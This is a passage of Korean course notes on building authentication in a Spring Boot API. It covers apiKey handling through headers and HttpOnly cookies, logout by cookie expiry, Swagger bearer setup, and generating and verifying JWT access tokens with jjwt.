    - after: `Cookie: myCookie=hello` ← 우리가 붙이지 않았는데 들어옴
  - 요청 상세 로그 켜는 법: `./gradlew bootRun --args='--spring.mvc.log-request-details=true --logging.level.org.springframework.web.servlet.DispatcherServlet=TRACE'`
- 확인: 크롬 개발자 도구 → Application 탭 → Cookies
- 일반 form 전송이든 fetch 든 똑같이 자동으로 붙는다.

## 46강 - HttpOnly 쿠키
- 핵심: HttpOnly 옵션을 건 쿠키는 자바스크립트로 읽을 수 없다. 그래도 브라우저는 요청마다 자동으로 보낸다. (코드 변경 없음)
- 왜: 43강처럼 XSS 스크립트가 실행돼도 `document.cookie` 로 열쇠를 꺼낼 수 없다 → 훔쳐갈 수 없다.
- 비유: 금고에 넣은 열쇠. 나(자바스크립트)는 못 꺼내지만, 문 앞에 가면 자동으로 문이 열린다(자동 전송).
- HttpOnly 쿠키 = 로컬 스토리지의 "계속 남아 있음" + 쿠키의 "자동 전송" + "자바스크립트로 못 읽음"
- HttpOnly 쿠키는 서버만 만들 수 있다 (`Set-Cookie: apiKey=...; HttpOnly`) → 48강에서 로그인 성공 시 서버가 만들어 준다.
- 스프링부트가 인증정보를 받는 두 가지 길
  - Authorization 헤더: 앱(모바일/데스크톱)용. 앱은 브라우저가 아니라 쿠키가 잘 안 된다.
  - 쿠키: 웹(브라우저)용

## 47강 - 헤더와 쿠키 둘 다 받기
- 핵심: 서버는 열쇠를 Authorization 헤더로도, 쿠키로도 받을 수 있게 만드는 게 좋다. (코드 변경 없음, 49강에서 구현)
- 왜: 앱과 웹은 환경이 다르다.
  - 앱(모바일/데스크톱): 브라우저가 아니라 쿠키가 잘 안 된다 → 헤더로 보낸다.
  - 웹(브라우저): 쿠키가 자동으로 붙고 HttpOnly 로 안전하다 → 쿠키로 보낸다.
- 둘 다 받으면 같은 API 하나로 앱과 웹을 모두 지원할 수 있다.
- 계획: Rq.getActor() 가 헤더를 먼저 보고, 없으면 쿠키에서 열쇠를 찾는다.

## 48강 - 로그인 성공하면 apiKey 쿠키 만들기
- 핵심: 로그인에 성공하면 서버가 응답에 `Set-Cookie: apiKey=...` 를 실어 보낸다 → 브라우저가 쿠키로 저장
- 왜: 이제 웹은 열쇠를 로컬 스토리지에 직접 넣지 않아도 된다. 서버가 쿠키로 넣어 주고, 이후 요청에 자동으로 따라간다.
- 요청 1번마다 편지 한 쌍
  - HttpServletRequest = 받은 편지(요청)
  - HttpServletResponse = 보낼 편지(응답) ← 여기에 쿠키를 싣는다
- 순서: 테스트 먼저(실패 확인) → 컨트롤러에서 `response.addCookie(...)` → 그 코드를 `rq.setCookie(name, value)` 로 옮김
  - Rq 에 응답 객체(resp)도 추가. 요청 객체처럼 대리 객체라 Rq 는 1개로 충분
- 확인: 로그인 응답 헤더에 `Set-Cookie: apiKey=...` 있음
- 아직 부족한 점 (49강에서 보완)
  - HttpOnly 가 아니다 → 자바스크립트로 읽을 수 있다
  - 경로(path) 지정이 없다 → 로그인 주소(/api/v1/members) 아래로만 쿠키가 따라간다
  - 서버가 아직 쿠키에서 열쇠를 읽지 않는다

## 49강 - 쿠키에 path=/, HttpOnly 설정
- 핵심: 열쇠 쿠키를 만들 때 `Path=/` 와 `HttpOnly` 를 붙였다.
  - 응답 헤더: `Set-Cookie: apiKey=...; Path=/; HttpOnly`
- 왜
  - Path=/ : 없으면 쿠키를 만든 주소(/api/v1/members) 아래로만 따라간다 → 글 쓰기(/api/v1/posts) 요청에는 안 붙는다.
  - HttpOnly : 자바스크립트로 못 읽게 해서 XSS 로 열쇠를 훔쳐가지 못하게 한다.
- 순서: 테스트에 path, HttpOnly 확인 추가(실패 확인) → Rq.setCookie 에 설정 추가 → 통과
- 브라우저에서 확인
  - 로그인 후 `document.cookie` → `""` (자바스크립트는 열쇠를 못 본다)
  - 그런데 `/api/v1/posts/1` 요청에는 `Cookie: apiKey=...` 가 붙어 있다 (자동 전송은 됨)
- 개발자 도구: Network 탭 → 로그인 요청 → 응답 헤더 Set-Cookie / Cookies 탭에서 HttpOnly 체크 확인

## 50강 - 이제 모든 요청에 apiKey 쿠키가 따라간다
- 핵심: 로그인 한 번 하면, 그 뒤로는 글 조회/작성/댓글 등 어떤 요청이든 `Cookie: apiKey=...` 가 자동으로 붙는다. (코드 변경 없음)
- 왜: 49강에서 Path=/ 를 붙였기 때문 (49강 실험에서 `/api/v1/posts/1` 요청에 쿠키가 붙어 있는 것 확인)
- 하지만 서버는 아직 Authorization 헤더만 본다 → 쿠키만 있으면 여전히 401-1
- 다음(51강): Rq.getActor() 가 헤더가 없으면 쿠키에서도 열쇠를 찾게 한다.

## 51강 - 쿠키로 온 열쇠로도 인증
- 핵심: `rq.getActor()` 가 Authorization 헤더에 열쇠가 없으면 apiKey 쿠키에서 찾는다.
  - 1순위 헤더(앱), 2순위 쿠키(웹). 둘 다 없으면 `401-1 로그인 후 이용해주세요.`
- 왜: 웹은 이제 열쇠를 HttpOnly 쿠키로 갖고 있다. 자바스크립트가 열쇠를 못 읽으니 헤더에 붙일 수도 없다 → 서버가 쿠키를 봐야 한다.
- 주의: 쿠키가 하나도 없으면 `req.getCookies()` 는 빈 배열이 아니라 null → null 체크 필요 (52강에서 Optional 로 정리)
- 순서: 테스트 먼저(쿠키만 보내서 내 정보 조회, 틀린 쿠키 → 401-3) 실패 확인 → 구현 → 통과
- 브라우저에서 확인 (49강 로그인으로 쿠키가 있는 상태, 헤더는 안 붙임)
  - `document.cookie` → `""` (자바스크립트는 열쇠를 못 봄)
  - `/api/v1/members/me` → `유저1님의 정보입니다.`
  - 글 작성 → 작성자 유저1 (확인 후 삭제)

## 52강 - getActor 정리 (getHeader, getCookieValue)
- 핵심: 길어진 `getActor()` 에서 "헤더 값 꺼내기", "쿠키 값 꺼내기" 를 작은 메서드로 뺐다. 동작은 그대로(리팩토링).
  1. 쿠키 null 체크를 Optional 로: `Optional.ofNullable(req.getCookies()).orElse(new Cookie[0])`
  2. `getCookieValue(name, defaultValue)` : 쿠키가 없거나 비어 있으면 기본값
  3. `getHeader(name, defaultValue)` : 헤더가 없거나 비어 있으면 기본값
- 왜
  - getActor() 는 "열쇠 찾기 → 회원 찾기" 흐름만 보이게 된다 (읽기 쉬움)
  - null 대신 기본값("")을 돌려주니 부르는 쪽에서 null 체크를 안 해도 된다
  - 다른 쿠키/헤더가 필요할 때 재사용할 수 있다
- 단계마다 테스트를 돌려서 통과 확인 (테스트를 고치지 않았는데 통과 = 동작이 그대로라는 증거)

## 25~52강 정리
| 문제 | 해결 |
| --- | --- |
| 헤더가 없을 때 응답 형식이 깨짐 | 25강 예외 처리 → 33강부터 Rq 가 401-1 |
| 아무나 남의 글/댓글 수정·삭제 | 27~30강 권한체크(403) → 36강 엔티티로 이동 |
| 인증 코드가 5곳에 복사 | 31~35강 Rq.getActor() |
| 권한 실패를 확인하는 테스트 없음 | 37~39강 |
| 내가 누구인지 알 방법 없음 | 40강 내 정보 API |
| 로컬 스토리지 열쇠는 XSS 로 털림 | 41~46강 → HttpOnly 쿠키 |
| 웹은 열쇠를 헤더에 못 붙임 | 48~49강 로그인 시 HttpOnly 쿠키 발급, 51강 쿠키로도 인증 |
| getActor 가 길고 null 체크가 지저분 | 52강 getHeader, getCookieValue |
- 남은 문제: 로그아웃(쿠키 삭제)이 없다 → 59강

## 53강 - 샘플 회원의 apiKey 를 username 과 똑같이
- 핵심: 샘플 회원 5명(system, admin, user1~3)은 apiKey 가 랜덤 값이 아니라 아이디와 같다. (user1 의 apiKey = `user1`)
- 왜: 랜덤 값은 매번 로그인해서 복사해 와야 한다. 아이디와 같으면 외워서 바로 테스트할 수 있다.
- 어떻게
  - `Member.modifyApiKey(apiKey)` 추가
  - `BaseInitData.work1()` 에서 회원을 만든 직후 `modifyApiKey(username)` 호출
- 주의
  - 실제 서비스에서는 이러면 안 된다(누구나 추측 가능) → 54강에서 운영모드가 아닐 때만 하도록 바꾼다.
  - 개발용 DB 에 이미 회원이 있으면 work1 이 건너뛰어져서 옛 apiKey 가 그대로 → `db_dev.mv.db` 를 지우고 다시 실행

## 54강 - 운영모드가 아닐 때만 apiKey 를 아이디로
- 핵심: apiKey 를 아이디와 같게 만드는 일은 개발/테스트 때만. 운영(실제 서비스)에서는 랜덤 값 그대로.
- 왜: apiKey 가 `admin` 이면 누구나 맞힐 수 있다. 개발할 때만 편하게 쓰고 운영에서는 막아야 한다.
- 어떻게
  - `AppConfig` 추가 : `AppConfig.isDev()`, `isTest()`, `isProd()`, `isNotProd()` 로 지금 모드를 어디서든 물어본다.
  - `BaseInitData.work1()` : `if (AppConfig.isNotProd()) member.modifyApiKey(...)`
- static 변수에 주입받기
  - `AppConfig.isDev()` 처럼 객체 없이 부르려면 `environment` 가 static 이어야 한다.
  - static 은 롬복(@RequiredArgsConstructor)이 못 넣어준다 → 직접 써야 한다.
  - 방법 1 생성자 주입 : 생성자에서 `AppConfig.environment = environment;`
  - 방법 2 세터 주입(적용) : `@Autowired` 붙인 세터에서 넣는다. 세터 자체에는 static 을 붙이면 안 된다.
- 왜 static 메서드로? `environment` 를 주입받지 않아도 되고, `environment.matchesProfiles("dev")` 보다 읽기 쉽다.
- 강의 코드와 다르게 한 점
  - 조건 없는 `modifyApiKey` 줄은 지웠다 (남겨두면 운영에서도 바뀐다)
  - `isTest()` 의 잘못 붙은 `!` 를 뺐다

## 55강 - 로그아웃 (HttpOnly 쿠키는 서버만 지울 수 있다)
- 핵심: `DELETE /api/v1/members/logout` → 서버가 apiKey 쿠키를 지워 준다. 응답 `200-1 로그아웃 되었습니다.`
- 왜: HttpOnly 쿠키는 자바스크립트가 읽지도 지우지도 못한다 → 로그아웃은 서버가 해줘야 한다.
- 어떻게 지우나
  - 서버가 브라우저 안의 쿠키를 직접 지울 수는 없다.
  - 같은 이름으로 "값은 비우고 수명 0초"인 쿠키를 응답에 싣는다 → `Set-Cookie: apiKey=; Max-Age=0; Path=/; HttpOnly`
  - 브라우저는 Max-Age=0 인 쿠키를 받자마자 스스로 지운다.
  - Path 는 만들 때와 같아야(/) 같은 쿠키로 인식해서 지워진다.
- 코드: `Rq.deleteCookie(name)` 추가, 컨트롤러 `logout()` 에서 `rq.deleteCookie("apiKey")`
- 순서: 테스트 먼저(쿠키 값 비었는지, Max-Age=0, Path=/, HttpOnly) 실패 확인 → 구현 → 통과
- 포스트맨: 로그아웃 요청의 Post Response Script 에 `pm.collectionVariables.set("apiKey", "");` → 저장해 둔 apiKey 도 비운다.

## 56강 - 쿠키 덕분에 API 문서 화면에서도 로그인/로그아웃이 된다
- 핵심: http://localhost:8080/swagger-ui/index.html 에서 로그인을 실행하면, 그 뒤 글 작성 등이 그냥 된다. (코드 변경 없음)
- 왜: 문서 화면도 브라우저에서 열리는 웹 페이지다 → 로그인 응답의 apiKey 쿠키를 브라우저가 저장하고, 이후 요청에 자동으로 붙인다.
- 확인한 흐름 (쿠키만 사용, 헤더 없음)
  1. 로그인 전 내 정보 → `401-1 로그인 후 이용해주세요.`
  2. 로그인 → 응답 헤더 `Set-Cookie: apiKey=user1; Path=/; HttpOnly`
  3. 내 정보 → `유저1님의 정보입니다.`
  4. 로그아웃 → 응답 헤더 `Set-Cookie: apiKey=; Expires=1970년...; Path=/; HttpOnly` (이미 지난 만료시각 = 즉시 삭제)
  5. 내 정보 → 다시 `401-1`
- 쿠키 보는 곳: 개발자도구(F12) → Application → Cookies

## 57강 - 문서 화면에 로그인(Authorize) 버튼 추가
- 핵심: 문서 화면의 자물쇠 버튼에 열쇠를 넣어두면, 문서에서 보내는 요청에 `Authorization: Bearer 열쇠` 헤더가 붙는다.
- 왜: 56강의 쿠키 방식은 웹에서만 통한다. 앱이 쓰는 헤더 방식도 문서에서 시험해 볼 수 있어야 한다.
- 어떻게 (둘 다 있어야 한다)
  1. `SpringDocConfig` 에 `@SecurityScheme(name = "bearerAuth", type = HTTP, scheme = "bearer", bearerFormat = "JWT")` → 버튼이 생긴다
  2. 컨트롤러 3개에 `@SecurityRequirement(name = "bearerAuth")` → 버튼에 넣은 열쇠를 그 컨트롤러의 요청에 붙인다
  - 1번만 있으면 버튼은 생기지만 요청에 열쇠가 안 붙는다.
- 사용: Authorize → `user1` 입력 (`Bearer ` 는 자동으로 붙는다) → 내 정보 실행 → `유저1님의 정보입니다.`
- 확인: 문서 정보(/v3/api-docs/apiV1)에 bearerAuth 설정이 생기고, 글 작성 요청에 연결된 것 확인

## 58강 - 글 쓰기에서 인증이 처리되는 흐름
- 코드 변경 없음. 지금까지 만든 것이 글 쓰기 한 번에 어떻게 이어지는지 정리.
- 흐름
  1. 로그인 : 아이디/비밀번호 확인 → 응답 본문에 apiKey + 응답 헤더에 apiKey 쿠키(HttpOnly)
  2. 글 쓰기 요청에 열쇠가 실려 온다
     - 앱/포스트맨/문서의 Authorize : `Authorization: Bearer 열쇠` 헤더
     - 웹 브라우저 : apiKey 쿠키 (자동으로 붙는다)
  3. 컨트롤러가 `rq.getActor()` 호출
     - 1순위 헤더, 2순위 쿠키에서 열쇠를 꺼낸다
     - 없으면 401-1, 헤더 형식이 틀리면 401-2
     - `SELECT * FROM member WHERE api_key = ?` 로 회원을 찾는다. 없으면 401-3
  4. 찾은 회원을 작성자로 해서 글 저장 (INSERT)
- 기억할 점: 인증 때문에 요청마다 회원 조회(SELECT)가 한 번씩 꼭 일어난다 → 60강부터 이걸 줄이는 방법(JWT)을 배운다.

## 59강 - 쿠키 삭제 함수 정리
- 핵심: `deleteCookie(name)` 가 쿠키를 직접 만들지 않고 `setCookie(name, null)` 을 부른다. 동작은 그대로(리팩토링).
- 왜: 쿠키 만드는 코드(Path=/, HttpOnly)가 두 군데 있으면 한쪽만 고쳐서 어긋날 수 있다 → 한 곳으로.
- `setCookie` : 값이 비어 있으면(null, "") "지워라" 로 보고 `setMaxAge(0)`
- 쿠키의 수명
  - 수명을 안 정한 쿠키(세션 쿠키) : 브라우저를 완전히 닫으면 지워진다. 지금 apiKey 쿠키가 이것.
  - 수명을 정한 쿠키(영구 쿠키) : Max-Age=86400 이면 1일. 브라우저를 껐다 켜도 남는다 → 자동 로그인, 장바구니
- 테스트를 고치지 않았는데 통과 = 동작이 그대로라는 증거

## 60강 - 3부 시작: 엑세스 토큰(JWT)을 들여올 예정
- 핵심: 지금 쓰는 apiKey 는 앞으로 "리프레시 토큰" 역할을 하고, 요청 인증에는 JWT 로 만든 "엑세스 토큰" 을 새로 쓴다. (코드 변경 없음)
- 엑세스 토큰
  - 서버가 로그인한 사람에게 주는 임시 출입증. 보통 JWT 로 만든다.
  - 출입증 안에 "누구인지(id, username 등)" 와 "언제까지 유효한지" 가 적혀 있다.
  - 요청할 때 헤더(또는 쿠키)에 실어 보내면, 서버는 출입증만 보고 누구인지 안다 → DB 를 안 봐도 된다.
  - 수명이 짧다. 끝나면 리프레시 토큰으로 새로 받는다.
- JWT : JSON Web Token. 정보를 안전하게 주고받는 표준 형식. 디지털 신분증 같은 것.
- 둘의 차이
  - 수명 : 엑세스 토큰은 짧다(15분~1시간) / 리프레시 토큰은 길다(원하는 만큼)
  - 중간에 못 쓰게 만들기 : 엑세스 토큰은 불가능 / 리프레시 토큰은 가능(서버에서 지우면 끝)
  - 서버 부담 : 엑세스 토큰은 없음(DB 조회 X) / 리프레시 토큰은 있음(DB 조회 O)
  - 용도 : 엑세스 토큰은 요청 인증 / 리프레시 토큰은 새 엑세스 토큰 발급 (이걸로 인증도 가능)
- 왜 둘 다? 엑세스 토큰은 빠르지만 중간에 못 막는다 → 수명을 짧게. 짧으면 자주 끊기니까 → 오래 가고 막을 수 있는 리프레시 토큰으로 다시 받는다.

## 61강 - 지금 구조: 요청마다 회원 조회 쿼리가 실행된다
- 핵심: 인증이 필요한 요청이 올 때마다 `SELECT * FROM member WHERE api_key = ?` 가 한 번씩 실행된다. (코드 변경 없음)
- 왜: apiKey 는 그냥 랜덤 글자라서, 그것만 봐서는 누구 것인지 알 수 없다 → DB 에 물어봐야 한다. (`rq.getActor()` → `memberService.findByApiKey(apiKey)`)
- 직접 확인: `Authorization: Bearer user1` 로 내 정보 요청 → 서버 로그에 `select ... from member where api_key=?` (값 user1) 이 찍힌다.
- 글 쓰기라면 쿼리 2번 : 회원 조회(SELECT) + 글 저장(INSERT)

## 62강 - apiKey 방식은 DB 조회가 꼭 필요하다
- 핵심: apiKey 가 진짜인지 알려면 DB 를 볼 수밖에 없다. 나쁜 방식은 아니지만 더 좋은 방식이 있다. (코드 변경 없음)
- 왜 꼭 필요한가: apiKey 자체에는 아무 정보가 없다. "진짜 목록(DB)" 과 대조해야만 진짜인지, 누구 것인지 알 수 있다.
- 나쁘지 않은 점: 단순하다. 서버에서 apiKey 를 바꾸거나 지우면 바로 못 쓰게 만들 수 있다.
- 아쉬운 점: 요청이 많아질수록 DB 가 "누구세요?" 질문만으로도 바빠진다.
- 더 좋은 방식(63강): 열쇠 자체를 보고 진짜인지 판단할 수 있으면 DB 를 안 봐도 된다.

## 63강 - 엑세스 토큰은 시크릿 키로 만든다 → 서버에 저장할 필요가 없다
- 핵심: 엑세스 토큰은 서버만 아는 "시크릿 키" 로 서명해서 만든다. 서버는 시크릿 키만 있으면 토큰이 위조됐는지 바로 알 수 있다. (코드 변경 없음)
- 왜 빠른가
  - DB 조회가 필요 없다 (서버가 토큰을 직접 검사)
  - 토큰을 서버 메모리나 DB 에 저장해 둘 필요도 없다
- 위조지폐 비유
  - 방법 1(느림) : 일련번호를 한국은행 DB 에서 조회 → apiKey
  - 방법 2(빠름) : 전문가가 지폐 자체를 보고 판단 → 엑세스 토큰
- JWT 가 왜 필요한지 단계별로
  1. `{id: 1}` 만 보낸다 → 정보가 부족해서 결국 회원 조회(SELECT)가 필요
  2. `{id: 1, username: "admin", name: "홍", ...}` 을 보낸다 → 조회는 필요 없지만, 누가 고쳐서 보냈는지 알 방법이 없다
  3. JWT = 위 내용 + 서명 → 고쳤는지 바로 알 수 있다. 대신 시크릿 키가 새어 나가면 안 된다.
- 서명 : 내용이 바뀌지 않았다는 증거. 편지 = JSON, 봉인 도장 = 시크릿 키로 만든 서명.

## 64강 - JWT 라이브러리(jjwt) 추가, AuthTokenService 준비
- 핵심: JWT 를 만들 도구(jjwt)를 들여오고, 토큰 일을 맡을 `AuthTokenService` 를 빈 껍데기로 만들었다.
- 왜: 서명 계산을 직접 짜는 건 어렵고 위험하다 → 검증된 라이브러리 사용. 토큰 관련 코드는 한 곳에 모은다.
- build.gradle.kts : `jjwt-api`(우리가 쓰는 부분), `jjwt-impl` / `jjwt-jackson`(실행할 때 실제로 일하는 부분) 0.13.0
  - 인텔리제이는 그레이들 새로고침을 해야 인식한다.
- 테스트: `AuthTokenServiceTest.t1` "authTokenService 서비스가 존재한다."
- JWT 를 만들 때 필요한 것
  - 서명키 (시크릿 키)
  - 서명 방식 (알고리즘)
  - 담을 내용 (클레임). 예) {name="Paul", age=20}
  - 만든 시각(iat), 만료 시각(exp)

## 65강 - JWT 생성 테스트
- 핵심: 테스트에서 jjwt 로 `{name="Paul", age=23}` 을 담은 JWT 를 직접 만들어 봤다.
- 만드는 순서
  1. 시크릿 키 준비 : `Keys.hmacShaKeyFor(긴 글자.getBytes())`
  2. 만든 시각, 만료 시각(1년 뒤) 정하기
  3. `Jwts.builder().claims(내용).issuedAt(만든 시각).expiration(만료 시각).signWith(시크릿 키).compact()`
- 결과: `eyJhbGci....eyJuYW1l....t8xL73Su...` 처럼 점(.)으로 나뉜 세 덩어리
  - 첫째 : 서명 방식 / 둘째 : 담은 내용(+ iat, exp) / 셋째 : 서명(도장)
- JWT 는 암호화가 아니다
  - 둘째 덩어리는 모양만 바꾼 것(Base64 인코딩) → 시크릿 키 없이도 누구나 읽을 수 있다. 봉투에 넣은 편지.
  - 그래서 비밀번호 같은 민감한 정보는 넣으면 안 된다.
  - 시크릿 키가 막는 건 "읽기" 가 아니라 "몰래 고치기".
- 확인 사이트: https://jwt.is/ (토큰 + 시크릿 키 입력 → 내용과 서명이 맞는지 보여 준다. 테스트용만 넣기)
- 설계: AuthTokenService 는 MemberService 에서만 쓴다. AuthTokenService 는 jjwt 를 직접 쓰지 않고 `Ut.jwt` 도우미를 쓴다.

## 66강 - Ut.jwt.toString 으로 편하게 JWT 생성
- 핵심: 65강의 긴 JWT 생성 코드를 `Ut.jwt.toString(시크릿 키, 수명(초), 내용)` 한 번 호출로 줄였다.
- 왜
  - 토큰을 만들 때마다 긴 코드를 반복하지 않으려고
  - jjwt 를 직접 다루는 코드를 한 곳(Ut)에만 둔다 → 다른 코드는 jjwt 를 몰라도 되고, 라이브러리를 바꿔도 여기만 고치면 된다
- `Ut` : 도우미 함수 모음(com.back.standard.util). `jwt` 는 그 안의 클래스인데 `Ut.jwt.toString(...)` 으로 읽히게 일부러 소문자 이름.
- 테스트: 수명/시크릿 키를 필드로 올려 같이 쓰고, `t3` 에서 도우미로 JWT 생성

## 67강 - 엑세스 토큰 안에는 회원 정보가 들어 있어야 한다
- 핵심: 엑세스 토큰(JWT)에 회원 정보(id, username 등)를 담아 두면, 서버는 토큰만 읽고 누구인지 안다 → 회원 조회가 사라진다. (코드 변경 없음)
- 글 쓰기로 비교
  - apiKey 방식 : 로그인 때 apiKey 발급 → 글 쓰기 요청에 apiKey → 서버가 DB 에서 회원 조회 → 글 저장. 쿼리 2번(SELECT, INSERT)
  - 엑세스 토큰 방식 : 로그인 때 토큰 발급 → 글 쓰기 요청에 토큰 → 서버가 토큰을 읽어 회원 확인 → 글 저장. 쿼리 1번(INSERT)
- 그래서 토큰에 꼭 들어가야 하는 것: "이 요청을 보낸 사람이 누구인지" 알 수 있는 최소한의 회원 정보. (비밀번호 같은 건 넣지 않는다 - 65강)

## 68강 - genAccessToken : 회원 정보를 담은 엑세스 토큰 만들기
- 핵심: `authTokenService.genAccessToken(member)` → 회원의 id, username 이 담긴 엑세스 토큰(JWT)
- 왜: 토큰 안에 "누구인지" 가 들어 있어야 서버가 DB 조회 없이 요청한 사람을 알 수 있다 (67강)
- 구현: `Ut.jwt.toString(시크릿 키, 1년, Map.of("id", id, "username", username))`
- 테스트 `t4` : user1 로 토큰 생성 → 내용을 풀어 보면 `{"id":3,"username":"user1","iat":...,"exp":...}`
- 엑세스 토큰 = 사용자 인증 정보를 담은 토큰. 보통 JWT 로 만든다.
- 남은 숙제: 시크릿 키와 수명이 코드에 직접 적혀 있다 → 73강에서 설정파일로

## 69강 - JWT 가 진짜인지 확인하고, 내용(payload) 꺼내기
- 핵심: 토큰을 받아서 시크릿 키로 서명을 확인하고, 담긴 내용을 꺼낸다. (만들기의 반대)
- 왜: 서버가 실제로 할 일. 요청에 실려 온 토큰이 위조되지 않았는지 확인하고 "누구인지" 를 읽어야 한다.
- 코드: `Jwts.parser().verifyWith(시크릿 키).build().parseSignedClaims(jwt).getPayload()`
  - 확인과 꺼내기가 한 번에 일어난다. 위조됐거나 만료됐으면 이 줄에서 예외가 터진다.
- 테스트 `t2` : 꺼낸 내용에 넣었던 `name=Paul, age=23` 이 그대로 있는지 확인
  - 꺼낸 내용에는 iat, exp 가 더 있어서 "같다" 가 아니라 "포함한다(containsAllEntriesOf)" 로 비교
- payload = JWT 에 담긴 내용

## 70강 - Ut.jwt.isValid : 토큰이 진짜인지 물어보기
- 핵심: `Ut.jwt.isValid(시크릿 키, 토큰)` → 진짜면 true, 아니면 false
- 왜: 쓰는 쪽이 매번 예외를 잡는 코드를 쓰지 않아도 되게. "진짜야?" → 예/아니오.
- 구현: 69강의 확인 코드를 try 안에 넣고, 예외가 나면 false / 무사히 열리면 true
- false 가 되는 경우: 위조된 토큰, 만료된 토큰, 형식이 틀린 글자, 다른 시크릿 키로 만든 토큰
- 테스트 `t3` : 만든 토큰은 true, 끝에 한 글자를 덧붙인 토큰은 false (뒤의 것은 강의에 없지만 추가)

## 71강 - Ut.jwt.payload : 토큰에서 내용 꺼내기
- 핵심: `Ut.jwt.payload(시크릿 키, 토큰)` → 토큰에 담긴 내용(Map). 진짜 토큰이 아니면 null.
- 왜: isValid 는 "진짜야?" 만 답한다. 서버가 정말 원하는 건 그 안의 "누구인지".
- 구현: 69강의 꺼내기 코드를 옮기고, 결과를 흔한 `Map<String, Object>` 로 바꿔서 돌려준다 → 받는 쪽은 jjwt 를 몰라도 된다.
- 주의: 가짜 토큰이면 null → 쓰는 쪽에서 null 확인 필요
- 테스트 `t3` : 꺼낸 내용에 `name=Paul, age=23` 이 그대로 있는지 확인

## 72강 - authTokenService.payload : 엑세스 토큰에서 회원 정보 꺼내기
- 핵심: `authTokenService.payload(엑세스 토큰)` → `{id, username}`. 진짜 토큰이 아니면 null. (68강 "만들기" 의 짝)
- 왜: `Ut.jwt.payload` 는 시크릿 키를 매번 넘겨야 하는 범용 도구. 서비스가 시크릿 키를 알아서 넣어 주면 쓰는 쪽은 토큰만 넘기면 된다.
- 구현
  - 시크릿 키, 수명을 필드로 올렸다 (만들 때와 꺼낼 때 같은 값을 써야 한다)
  - 토큰에는 iat, exp 도 들어 있다 → id, username 만 골라서 돌려준다
- 테스트 `t4` : user1 의 토큰을 만들고 → 다시 꺼낸 정보가 user1 의 id, username 과 같다
  - 토큰만으로 누구인지 알 수 있다 = DB 를 안 봐도 된다 (3부의 목표)

## 73강 - 시크릿 키와 엑세스 토큰 수명을 설정파일에서 관리
- 핵심: 코드에 적혀 있던 시크릿 키, 수명을 `application.yaml` 로 옮기고 `@Value("${...}")` 로 받아 쓴다.
- 왜
  - 환경마다 값이 다르다(개발용 키, 운영용 키) → 코드를 안 고치고 바꿀 수 있어야 한다
  - 서비스와 테스트에 같은 값이 두 번 적혀 있었다 → 한 곳으로
- 설정
  - `custom.jwt.secretKey` : 시크릿 키
  - `custom.accessToken.expirationSeconds: "#{60*20}"` : 계산식. 1200초 = 20분 (1년 → 20분으로 짧아짐)
- 주의: 실제 서비스에서는 시크릿 키를 파일에 적어 깃에 올리면 안 된다. (지금 값은 강의용 예시)

## 74강 - 로그인하면 엑세스 토큰도 발급 (apiKey 는 계속 사용)
- 핵심: 로그인 응답에 apiKey 와 함께 accessToken 도 준다. 본문에도 넣고, 쿠키로도 심는다. 로그아웃하면 두 쿠키를 모두 지운다.
- 왜: 엑세스 토큰을 쓰려면 먼저 클라이언트에게 줘야 한다. apiKey 는 리프레시 토큰 역할로 계속 필요하다(60강).
- 코드
  - `MemberLoginResBody` 에 `accessToken` 추가
  - `login()` : `memberService.genAccessToken(member)` → `rq.setCookie("accessToken", accessToken)`
  - `logout()` : `rq.deleteCookie("accessToken")` 추가
  - `MemberService.genAccessToken(member)` : 실제 일은 AuthTokenService 에게 넘긴다
  - `AuthTokenService` 의 메서드에서 public 제거 → 같은 패키지(MemberService)에서만 부를 수 있다
- 왜 AuthTokenService 를 감추나
  - 다른 곳은 AuthTokenService 를 몰라도 되고, 이미 잘 아는 MemberService 만 쓰면 된다 → 전체가 단순해진다
  - 그렇다고 기능을 전부 MemberService 로 옮기면 MemberService 가 너무 커진다(한 클래스는 한 가지 일만)
- 순서: 테스트 먼저(로그인 응답/쿠키에 accessToken, 로그아웃 때 삭제) 실패 확인 → 구현 → 통과
- 강의 코드와 다르게 한 점: 테스트에서 accessToken 쿠키의 HttpOnly 를 확인할 때 apiKey 쿠키를 보던 것을 accessToken 쿠키로 고쳤다

## 75강 - getActor 가 accessToken 을 먼저 쓴다 (apiKey 는 필수, accessToken 은 선택)
- 핵심: 요청에 accessToken 이 있고 진짜면 그걸로 회원을 확인한다. 없거나 가짜거나 만료됐으면 예전처럼 apiKey 로 확인한다.
- 왜: 엑세스 토큰은 20분이면 끝난다. 그때 로그인이 풀리면 안 되니까, 오래 가는 apiKey 가 뒤를 받쳐 준다.
- 열쇠를 보내는 방법
  - 헤더 : `Authorization: Bearer apiKey` 또는 `Authorization: Bearer apiKey accessToken` (공백으로 구분)
  - 쿠키 : apiKey 쿠키, accessToken 쿠키
- getActor 순서
  1. 헤더(없으면 쿠키)에서 apiKey, accessToken 을 꺼낸다
  2. apiKey 가 없으면 401-1 (apiKey 는 필수)
  3. accessToken 이 있으면 `memberService.payload(accessToken)` → 진짜면 그 안의 id 로 회원을 찾는다
  4. 3번에서 못 찾았으면 apiKey 로 회원을 찾는다. 없으면 401-3
- 아직 남은 것: 3번에서 `findById` 로 여전히 DB 를 본다(임시 코드). 다음에 DB 조회 없이 토큰 내용만으로 회원 객체를 만들 예정.
- `MemberService` 에 `payload(accessToken)`, `findById(id)` 추가 (AuthTokenService 는 계속 감춘다)
- 추가한 테스트(강의에 없음)
  - `t13` : apiKey 가 틀려도 accessToken 이 올바르면 통과 → accessToken 이 먼저 쓰인다는 증거
  - `t14` : accessToken 이 가짜여도 apiKey 가 올바르면 통과 → apiKey 가 뒤를 받친다는 증거
- 포스트맨: 컬렉션 Authorization 을 `Bearer {{apiKey}} {{accessToken}}` 으로, 로그인 요청의 Post Response Script 에서 apiKey 와 accessToken 을 둘 다 컬렉션 변수에 저장
